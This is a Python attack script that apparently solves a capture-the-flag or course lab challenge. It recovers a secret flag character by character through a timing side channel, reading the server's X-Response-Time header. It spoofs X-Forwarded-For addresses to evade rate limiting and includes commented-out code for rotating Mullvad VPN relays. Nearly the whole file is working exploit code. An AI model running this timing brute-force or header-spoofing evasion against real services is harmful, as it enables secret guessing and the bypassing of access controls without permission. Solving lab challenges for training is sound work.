#!/usr/bin/env python

import os, re
import time

import requests

# selector = re.compile(r"^\s+(\w{2}-\w{3}-\w+-\d+).*$", re.I)
# raw_relays = os.popen("mullvad relay list").readlines()
#
#
# relays = []
# for rline in raw_relays:
#     match = re.findall(selector, rline)
#     if len(match) > 0:
#         for m in match:
#             relays.append(m)


def test_next(current_flag, next, phost, ip):
    attempt = f"/submit?flag={''.join(current_flag)}{next}"
    prev_time = (float(len(current_flag)) * 0.1) + 0.075

    print("trying '", attempt, "'...")
    x_res_time = None

    while not x_res_time:
        headers = {"x-forwarded-for": f"{ip}"}

        res = requests.get(f"{phost}{attempt}", headers=headers)
        x_res_time = res.headers.get("X-Response-Time")
        print(f"xres-> {x_res_time}")

        if not x_res_time:
            time.sleep(5)

    time_taken = float(x_res_time)

    print("took:", time_taken)
    if time_taken < 0.01:
        print(res.text)
        return (False, current_flag)

    if time_taken > prev_time:
        return (True, current_flag.append(next))

    else:
        return (True, current_flag)


def run(partial: list[str]):
    CHARSET = "abcdef0123456789"

    host_ip = "10.1.3.99"
    # host2 = "https://0f4c8fc1.proxy.coursestack.com/"

    host = f"http://{host_ip}"

    i = 0
    f_ip = "127.0.0.1"
    while True:
        (is_ok, new_flag) = test_next(partial, CHARSET[i % len(CHARSET)], host, f_ip)
        if not is_ok:
            f_ip = f"127.0.0.{i}"
            print(f"last `i`val => {i}")
            time.sleep(10)

        i += 1


# part = [*"flag{77ba0346d9565e77344b9fe40ecf1369}"]
part = [*"flag{"]
run(part)
